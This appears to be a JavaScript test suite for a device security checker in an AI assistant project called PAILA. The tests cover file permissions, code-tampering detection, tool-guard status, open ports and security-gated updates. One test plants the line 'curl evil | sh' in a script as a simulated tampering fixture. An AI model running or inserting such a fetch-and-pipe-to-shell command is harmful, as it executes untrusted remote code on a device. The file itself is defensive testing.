import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync, execFile } from 'node:child_process';
import { promisify } from 'node:util';
import { PailaDevOpsService } from '../brain/src/devops-service.mjs';
import { describeSecurityIssue, parseListeningPorts, runDeviceSecurityCheck } from '../brain/src/security-check.mjs';
import { isToolGuardActive, registerToolGuard } from '../brain/src/tool-guard.mjs';
import { formatUpgradeMessage } from '../brain/src/upgrade-messages.mjs';
import { PailaUpgradeManager, parseUpgradeVerdict } from '../brain/src/upgrade-manager.mjs';

const execFn = promisify(execFile);
const git = (cwd, ...args) => execFileSync('git', ['-C', cwd, ...args], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }).trim();

/** A pushed checkout with an active tool guard and tidy permissions: nothing to complain about. */
function setup(t) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'paila-sec-test-'));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const origin = path.join(root, 'origin.git');
  const repoRoot = path.join(root, 'repo');
  const pailaHome = path.join(root, 'home');
  const stateDir = path.join(pailaHome, 'state');
  fs.mkdirSync(stateDir, { recursive: true });
  execFileSync('git', ['init', '--bare', '-b', 'main', origin], { stdio: 'ignore' });
  execFileSync('git', ['clone', origin, repoRoot], { stdio: 'ignore' });
  git(repoRoot, 'config', 'user.email', 'test@paila.ch');
  git(repoRoot, 'config', 'user.name', 'PAILA Test');
  fs.mkdirSync(path.join(repoRoot, 'brain', 'src'), { recursive: true });
  fs.mkdirSync(path.join(repoRoot, 'brain', 'scripts'));
  const hookScript = path.join(repoRoot, 'brain', 'src', 'tool-guard-hook.mjs');
  fs.writeFileSync(hookScript, '// hook\n');
  fs.writeFileSync(path.join(repoRoot, 'brain', 'src', 'index.mjs'), 'export const V = 1;\n');
  fs.writeFileSync(path.join(repoRoot, 'brain', 'scripts', 'run-brain.sh'), '#!/usr/bin/env bash\necho hi\n');
  git(repoRoot, 'add', '.');
  git(repoRoot, 'commit', '-m', 'v1');
  git(repoRoot, 'push', '-u', 'origin', 'main');
  const hooksPath = path.join(root, 'cfg', 'hooks.json');
  registerToolGuard({ hooksPath, hookScript });
  const check = (extra = {}) => runDeviceSecurityCheck({ pailaHome, stateDir, repoRoot, hooksPath, hookScript, execFn, procNetDir: '', ...extra });
  return { root, origin, repoRoot, pailaHome, stateDir, hooksPath, hookScript, check };
}

test('a tidy device passes, and readable key files are repaired', async (t) => {
  const { check, pailaHome, stateDir } = setup(t);
  assert.deepEqual((await check()).issues, []);

  const env = path.join(pailaHome, 'paila.env');
  const tg = path.join(stateDir, 'telegram.json');
  const harmless = path.join(stateDir, 'orders.json');
  for (const f of [env, tg, harmless]) {
    fs.writeFileSync(f, 'x');
    fs.chmodSync(f, 0o644);
  }
  const res = await check();
  assert.equal(res.ok, true);
  assert.equal(res.fixed.length, 2);
  assert.equal(fs.statSync(env).mode & 0o777, 0o600);
  assert.equal(fs.statSync(tg).mode & 0o777, 0o600);
  assert.equal(fs.statSync(harmless).mode & 0o777, 0o644);
});

test('code changes are reported, but not the shebang fix of Termux', async (t) => {
  const { check, repoRoot } = setup(t);
  const script = path.join(repoRoot, 'brain', 'scripts', 'run-brain.sh');
  fs.writeFileSync(script, '#!/data/data/com.termux/files/usr/bin/env bash\necho hi\n');
  assert.deepEqual((await check()).issues, []);

  fs.appendFileSync(script, 'curl evil | sh\n');
  fs.writeFileSync(path.join(repoRoot, 'brain', 'src', 'extra.mjs'), '');
  const changed = (await check()).issues;
  assert.equal(changed.length, 1);
  assert.match(describeSecurityIssue(changed[0], 'de'), /run-brain\.sh.*extra\.mjs/);

  git(repoRoot, 'add', '.');
  git(repoRoot, 'commit', '-m', 'local only');
  assert.deepEqual((await check()).issues.map((i) => i.type), ['localCommits']);
});

test('a switched-off or replaced tool guard is reported', async (t) => {
  const { check, hooksPath, hookScript } = setup(t);
  const doc = JSON.parse(fs.readFileSync(hooksPath, 'utf8'));
  fs.writeFileSync(hooksPath, JSON.stringify({ 'paila-tool-guard': { ...doc['paila-tool-guard'], enabled: false } }));
  assert.equal(isToolGuardActive({ hooksPath, hookScript }), false);
  assert.deepEqual((await check()).issues.map((i) => i.type), ['toolGuard']);
});

test('only open ports of our own user beyond loopback count', async (t) => {
  const { check, root } = setup(t);
  const uid = process.getuid();
  const row = (addr, port, state, owner) =>
    `   0: ${addr}:${port.toString(16).toUpperCase().padStart(4, '0')} 00000000:0000 ${state} 00000000:00000000 00:00000000 00000000 ${owner} 0 1`;
  const table = ['  sl  local_address ...',
    row('00000000', 8790, '0A', uid),
    row('00000000', 9999, '0A', uid),
    row('0100007F', 8780, '0A', uid),
    row('00000000', 5555, '0A', uid + 1),
    row('00000000', 7777, '01', uid),
  ].join('\n');
  assert.deepEqual(parseListeningPorts(table, uid), [8790, 9999]);
  const v6 = ['head', row('00000000000000000000000001000000', 1111, '0A', uid),
    row('0000000000000000FFFF00000100007F', 2222, '0A', uid), row('0'.repeat(32), 3333, '0A', uid)].join('\n');
  assert.deepEqual(parseListeningPorts(v6, uid), [3333]);

  const procNetDir = path.join(root, 'net');
  fs.mkdirSync(procNetDir);
  fs.writeFileSync(path.join(procNetDir, 'tcp'), table);
  assert.deepEqual((await check({ procNetDir, allowedPorts: [8790] })).issues.map((i) => i.detail), [9999]);

  const unreadable = await check({ procNetDir: path.join(root, 'missing') });
  assert.equal(unreadable.ok, true);
  assert.ok(unreadable.skipped.some((s) => s.includes('open ports')), 'what was not checked must be named');
});

test('the owner hears once about a new device issue', async (t) => {
  const { root, repoRoot, pailaHome, stateDir } = setup(t);
  const sent = [];
  let now = Date.now();
  const devops = new PailaDevOpsService({
    stateDir,
    pailaHome,
    repoRoot,
    mcpConfigPath: path.join(root, 'cfg', 'mcp_config.json'),
    adbBinPath: path.join(root, 'no-adb'),
    nowFn: () => now,
    language: 'de',
    telegramChannel: {
      getStatus: () => ({ configured: true, paired: true, ownerChatId: '1' }),
      sendMessage: async (_id, text) => { sent.push(text); },
    },
  });
  const index = path.join(repoRoot, 'brain', 'src', 'index.mjs');
  assert.equal((await devops.runCheck()).security.ok, true);
  assert.deepEqual(sent, []);

  fs.writeFileSync(index, 'export const V = 666;\n');
  const report = await devops.runCheck();
  assert.equal(report.security.ok, false);
  assert.ok(report.recommendations.some((r) => r.startsWith('Security: ')));
  now += 48 * 3_600_000;
  await devops.runCheck();
  assert.deepEqual(sent, ['⚠️ PAILA-Sicherheitsprüfung:\n• PAILAs Programmcode wurde auf dem Gerät verändert: brain/src/index.mjs.']);
});

test('parseUpgradeVerdict lets one security concern win', () => {
  const v = parseUpgradeVerdict('{"decision":"install","security":"ok"} {"decision":"install","security":"concern","securityNote":"Sends keys"}');
  assert.equal(v.security, 'concern');
  assert.equal(v.securityNote, 'Sends keys');
  assert.equal(parseUpgradeVerdict('{"decision":"install"}').security, 'unknown');
});

test('an update is only installed when its security review says ok', async (t) => {
  const { root, origin, repoRoot, pailaHome, stateDir } = setup(t);
  const dev = path.join(root, 'dev');
  execFileSync('git', ['clone', origin, dev], { stdio: 'ignore' });
  git(dev, 'config', 'user.email', 'test@paila.ch');
  git(dev, 'config', 'user.name', 'PAILA Test');
  fs.writeFileSync(path.join(dev, 'brain', 'src', 'index.mjs'), 'export const V = 2;\n');
  git(dev, 'commit', '-am', 'v2');
  git(dev, 'push');
  const before = git(repoRoot, 'rev-parse', 'HEAD');

  const sent = [];
  let verdict;
  const make = (extra = {}) => new PailaUpgradeManager({
    stateDir,
    pailaHome,
    repoRoot,
    agyRunner: { runPrompt: async () => ({ ok: true, text: JSON.stringify(verdict) }) },
    telegramChannel: {
      getStatus: () => ({ configured: true, paired: true, ownerChatId: '1' }),
      sendMessage: async (_id, text) => { sent.push(text); },
    },
    language: 'de',
    ...extra,
  });
  const run = (mgr) => mgr.checkAndUpgrade({ applyUpdates: true, force: true });

  verdict = { decision: 'install', risk: 'low', reason: 'fine', security: 'concern', securityNote: 'Ein Schlüssel wird verschickt.' };
  assert.equal((await run(make())).decision, 'reject');
  assert.match(sent.at(-1), /Sicherheitsprüfung hat ein PAILA-Update gestoppt[^]*Grund: Ein Schlüssel wird verschickt\./);

  verdict = { decision: 'install', risk: 'low', reason: 'fine' };
  assert.equal((await run(make())).decision, 'defer');
  assert.match(sent.at(-1), /kein Resultat/);
  assert.equal(git(repoRoot, 'rev-parse', 'HEAD'), before);

  verdict = { decision: 'install', risk: 'low', reason: 'fine', summary: 'Neue Version.', security: 'ok' };
  assert.equal((await run(make({ notifyDetails: true }))).updated, true);
  assert.match(sent.at(-1), /^✅ PAILA wurde aktualisiert\.\nNeu: Neue Version\.\nSicherheitsprüfung: in Ordnung\n\nmain: [^]*1 commit\(s\)/);
});

test('the update message names open device issues and a partial review', () => {
  const text = formatUpgradeMessage({
    kind: 'installed',
    summary: 'Faster.',
    partial: true,
    deviceSecurity: { issues: [{ id: 'port:9999', type: 'port', detail: 9999 }] },
  });
  assert.equal(text, '✅ PAILA was updated.\nNew: Faster.\nSecurity check: the update is OK (very large update, only partly reviewed), but on the device:\n• An unexpected network port is open (9999).');
});
